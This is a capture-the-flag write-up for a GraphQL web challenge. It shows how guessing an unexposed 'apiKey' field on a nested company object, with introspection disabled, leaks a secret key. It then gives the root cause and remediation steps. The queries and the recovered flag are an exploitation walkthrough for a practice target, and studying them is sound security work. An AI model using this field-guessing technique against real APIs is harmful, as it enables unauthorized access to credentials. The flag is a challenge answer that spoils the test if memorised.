# BuggedUp — CTF Write-up

![challenge](images/challenge.png)
![main page](images/main_page.png)

## Challenge Summary

BuggedUp is a CTF web challenge about a bug bounty program directory. The application displays multiple bug bounty programs, and the program data is loaded dynamically in the browser when the page opens.

The challenge description hints that the platform disabled the usual GraphQL schema tooling, but one company still has a hidden integration API key for its triage automation.

The goal is to read that key.

---

## Initial Recon

After opening the challenge site, I noticed that the program list was not hardcoded in the HTML. Instead, the browser fetched the data from a GraphQL endpoint.

![directory request](images/directory_request.png)

The main endpoint used by the application was:

```text
POST /graphql
```

The frontend loaded the public program directory with a GraphQL query similar to this:

```graphql
query Directory {
  programs {
    id
    handle
    title
    scopeSummary
    minBounty
    maxBounty
    responseHours
    managed
    launchedYear
    company {
      id
      name
      handle
      industry
      logoMonogram
      verified
    }
  }
}
```

From this response, I found the company referenced by the challenge:

```text
Tideline Health
```

Its program handle was:

```text
tideline-health
```

The Tideline Health program was also marked as self-run, which matched the hint about a company-issued triage automation key.

Relevant response data:

```json
{
  "id": "103",
  "handle": "tideline-health",
  "title": "Tideline Health Patient Portal",
  "managed": false,
  "company": {
    "id": "3",
    "name": "Tideline Health",
    "handle": "tideline-health",
    "industry": "Telehealth"
  }
}
```

---

## Understanding the Hint

The challenge mentioned that the security team trusted that disabling schema tooling would keep account data private.

This strongly suggested a GraphQL issue.

In GraphQL, disabling introspection can make the schema harder to explore, but it does not protect sensitive fields by itself. If a sensitive field still exists in the schema and has no proper authorization check, it can still be queried directly if the field name is guessed or discovered.

My hypothesis was:

```text
A sensitive field exists on one of the GraphQL objects, but it is not shown in the frontend.
```

Since the challenge specifically mentioned an integration API key, the most interesting object was the nested `company` object. The key belongs to the company, not to the public program listing itself.

---

## Testing the Program Query

The application allowed querying a single program by handle:

```graphql
query Program($h: String!) {
  program(handle: $h) {
    id
    handle
    title
    managed
    company {
      id
      name
      handle
      industry
      website
    }
  }
}
```

Variables:

```json
{
  "h": "tideline-health"
}
```

![program query](images/program_query.png)

The response confirmed that the Tideline Health program was reachable through the public GraphQL API:

```json
{
  "data": {
    "program": {
      "id": "103",
      "handle": "tideline-health",
      "title": "Tideline Health Patient Portal",
      "managed": false,
      "company": {
        "id": "3",
        "name": "Tideline Health",
        "handle": "tideline-health",
        "industry": "Telehealth",
        "website": "https://tidelinehealth.example"
      }
    }
  }
}
```

At this point, I checked whether the nested `company` object exposed any additional fields that were not used by the frontend.

---

## Finding the Hidden Field

Because the challenge mentioned an API key, I tested likely sensitive field names on the `company` object.

The important field turned out to be:

```text
apiKey
```

The final GraphQL query was:

```graphql
query Program($h: String!) {
  program(handle: $h) {
    company {
      name
      apiKey
    }
  }
}
```

Variables:

```json
{
  "h": "tideline-health"
}
```

![api key query](images/api_key_query.png)

The server returned the hidden API key:

```json
{
  "data": {
    "program": {
      "company": {
        "name": "Tideline Health",
        "apiKey": "WEBVERSE{84e54079a46c361462847e4a96481615}"
      }
    }
  }
}
```

---

## Flag

```text
WEBVERSE{84e54079a46c361462847e4a96481615}
```

---

## Why It Worked

The vulnerability was not caused by GraphQL introspection being enabled.

The challenge hinted that introspection or schema tooling had already been disabled. However, disabling introspection only makes the schema harder to discover. It does not prevent access to fields that are still present in the schema.

The public query path was:

```text
program(handle: "tideline-health")
  → company
  → apiKey
```

Because the `apiKey` field did not have proper field-level authorization, a normal user could query it directly.

---

## Root Cause

The root cause was missing field-level authorization in the GraphQL resolver.

The application exposed both public company profile data and private company secret data through the same `Company` object.

Public fields such as `name`, `handle`, `industry`, and `website` were expected to be visible. However, `apiKey` should not have been available to normal users through the same object.

Disabling introspection only hides schema discovery. It does not protect sensitive fields that are still queryable.

---

## Remediation

To fix this issue:

1. Remove `apiKey` from the public `Company` GraphQL type.
2. Separate public company data from private company settings.
3. Add field-level authorization checks to sensitive resolvers.
4. Only allow company administrators or internal services to access integration API keys.
5. Rotate the leaked Tideline Health API key.
6. Review GraphQL access logs for previous queries to sensitive fields.

---

## Conclusion

This CTF challenge demonstrates a common GraphQL security mistake: relying on disabled introspection as a security control.

Even without introspection, sensitive fields can still be accessed if they remain exposed in the schema and lack authorization checks.

By following the frontend GraphQL request, identifying the target program, and expanding the nested `company` object, the hidden `apiKey` field was discovered and the flag was recovered.

Final flag:

```text
WEBVERSE{84e54079a46c361462847e4a96481615}
```
